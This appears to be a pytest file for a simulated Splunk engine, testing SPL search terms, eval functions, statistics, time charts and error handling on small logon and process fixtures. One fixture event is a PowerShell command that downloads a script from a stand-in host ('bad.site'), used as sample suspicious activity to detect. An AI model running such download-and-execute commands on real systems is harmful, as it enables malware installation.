"""The SPL of the simulated Splunk (`simulator/spl/`): what the investigation writes is answered as Splunk would."""

from datetime import UTC, datetime, timedelta

import pytest
from simulator import spl

NOW = datetime(2027, 1, 1, 12, tzinfo=UTC)


def at(minutes):
    return (NOW - timedelta(minutes=minutes)).isoformat()


LOGON = [  # the newest first
    {"_time": at(5), "user": "anna", "src": "10.0.0.5", "host_name": "FS01", "action": "ok", "n": "9"},
    {"_time": at(10), "user": "anna", "src": "45.1.2.3", "host_name": "FS01", "action": "failed", "n": "10"},
    {"_time": at(70), "user": "bruno", "src": "45.1.2.3", "host_name": "DC01", "action": "failed", "n": "2"},
    {"_time": at(75), "user": "carla", "src": "", "host_name": "DC01", "action": "ok"},
]
PROCESS = [
    {"_time": at(1), "cmd": 'powershell -c "iwr https://bad.site/a.ps1"', "path": r"C:\Temp\a.exe"},
    {"_time": at(2), "cmd": "cmd.exe /c whoami", "path": r"C:\Windows\cmd.exe"},
]


def run(text):
    return spl.run(text, {"logon": LOGON, "process": PROCESS, "empty": []}, {}, NOW)


def column(text, name):
    return [r.get(name) for r in run(text)[1]]


@pytest.mark.parametrize(("terms", "users"), [
    ("user=anna OR user=bruno", ["anna", "anna", "bruno"]),
    ("action=failed user=anna OR user=bruno", ["anna", "bruno"]),  # OR first, as in the search command
    ("(action=failed AND user=anna) OR user=carla", ["anna", "carla"]),
    ("NOT (user=anna OR user=bruno)", ["carla"]),
    ('user IN ("ANNA", carl*)', ["anna", "anna", "carla"]),
    ("n>5", ["anna", "anna"]),  # as numbers
    ("src!=45*", ["anna"]),  # without the field it is not found
    ("NOT src=45*", ["anna", "carla"]),
    ("45.1.2.3", ["anna", "bruno"]),
    ('"FS01" failed', ["anna"]),
])
def test_the_terms_of_a_search(terms, users):
    assert column(f"index=logon {terms}", "user") == users


@pytest.mark.parametrize(("expression", "value"), [
    ('if(action="ok", "yes", "no")', "yes"),
    ('case(n>100, "many", n>5, "some", true(), "few")', "some"),
    ('coalesce(missing, user)', "anna"),
    ('user . "@" . host_name', "anna@FS01"),
    ('user + "!"', "anna!"),
    ("n * 2 + 1", 19),
    ("round(n / 4, 1)", 2.2),
    ('cidrmatch("10.0.0.0/8", src)', True),
    (r'match(src, "^10\.")', True),
    ('like(host_name, "FS%")', True),
    (r'replace(src, "(\d+)\.\d+$", "\1.x")', "10.0.0.x"),
    ('mvcount(split(src, "."))', 4),
    ('mvindex(split(src, "."), -1)', "5"),
    ('mvjoin(mvfilter(match(parts, "0")), "-")', None),
    ('strftime(_time, "%Y-%m-%d %H:%M")', "2027-01-01 11:55"),
    ('now() - _time', 300),
    ('strftime(relative_time(_time, "-1d@d"), "%d %H")', "31 00"),
    ('tonumber(strftime(_time, "%H")) >= 9 AND NOT user IN ("x", "y")', True),
    ('upper(substr(user, 1, 2))', "AN"),
    ("isnull(missing) XOR isnotnull(user)", False),
    ('tostring(3725, "duration")', "01:02:05"),
])
def test_the_functions_of_eval(expression, value):
    assert column(f"index=logon | head 1 | eval x={expression}", "x")[0] == value


def test_a_comparison_with_a_missing_field_is_not_true():
    assert column('index=logon | where n!=9', "user") == ["anna", "bruno"]
    assert column('index=logon | where isnull(n) OR n<5', "user") == ["bruno", "carla"]


def test_statistics():
    cols, rows = run('index=logon | stats count, dc(src) AS ips, values(action) as actions, count(eval(action="failed")) AS bad,'
                     ' max(n) latest(src) by user | sort - count, user')
    assert cols == ["user", "count", "ips", "actions", "bad", "max(n)", "latest(src)"]
    assert rows[0] == {"user": "anna", "count": 2, "ips": 2, "actions": ["failed", "ok"], "bad": 1, "max(n)": "10",
                       "latest(src)": "10.0.0.5"}
    assert [r["user"] for r in rows] == ["anna", "bruno", "carla"]
    assert run("index=empty | stats count")[1] == [{"count": 0}]
    assert len(run("index=logon | stats count by src")[1]) == 2  # an event without the field is in no group
    assert column("index=logon | eventstats count by user | where count>1", "user") == ["anna", "anna"]
    assert column("index=logon | reverse | streamstats count by user", "count") == [1, 1, 1, 2]


def test_times():
    cols, rows = run("index=logon | timechart span=1h count by action")
    assert cols == ["_time", "failed", "ok"] and [r["_time"][11:16] for r in rows] == ["10:00", "11:00"]
    assert [(r["failed"], r["ok"]) for r in rows] == [(1, 1), (1, 1)]
    assert [r["_time"][11:16] for r in run("index=logon | bin _time span=1h | stats count by _time")[1]] == ["10:00", "11:00"]
    first = column("index=logon | stats min(_time) as t | convert ctime(t)", "t")
    assert first == ["01/01/2027 10:45:00"]
    assert column("index=logon | transaction host_name maxspan=10m", "duration") == [300, 300]


def test_rex_and_what_shapes_the_results():
    assert column(r'index=process | rex field=cmd "(?<url>https?://[^\s\"]+)" | where isnotnull(url)', "url") == [
        "https://bad.site/a.ps1"]
    assert column(r'index=process path="C:\\Temp\\*"', "path") == [r"C:\Temp\a.exe"]
    assert column('index=process | regex cmd="(?i)POWERSHELL" | table cmd', "cmd") == [PROCESS[0]["cmd"]]
    cols, rows = run("index=logon | top limit=1 src")
    assert cols == ["src", "count", "percent"] and rows[0]["count"] == 2
    assert run("index=logon | fields user")[0] == ["_time", "user"] and run("index=logon | fields - _time, n, src")[0] == [
        "user", "host_name", "action"]
    assert run('index=logon | rename user AS "Account name" | table "Account name"')[1][0] == {"Account name": "anna"}
    assert column("index=logon | dedup user sortby _time", "n") == [None, "2", "10"]
    assert column("index=logon | fillnull value=none n | search n=none", "user") == ["carla"]
    assert run("index=logon | chart count over user by action")[0] == ["user", "failed", "ok"]


@pytest.mark.parametrize("text", [
    "index=nowhere", "user=anna", "index=logon | iplocation src", "index=logon | eval x=md9(user)", "index=logon | where (user=",
    'index=logon user="anna', "index=logon | stats foo(x)", "index=logon | rex \"(x)\"", "index=logon | head many",
    "index=logon | timechart span=abc count", "index=logon | eval user", 'index=logon | where match(user, "[")', "",
    "index=logon (user=anna", "index=logon | sort", "index=logon | bin n"])
def test_what_it_cannot_do_is_refused_with_a_reason(text):
    with pytest.raises(spl.SplError) as e:
        run(text)
    assert str(e.value)
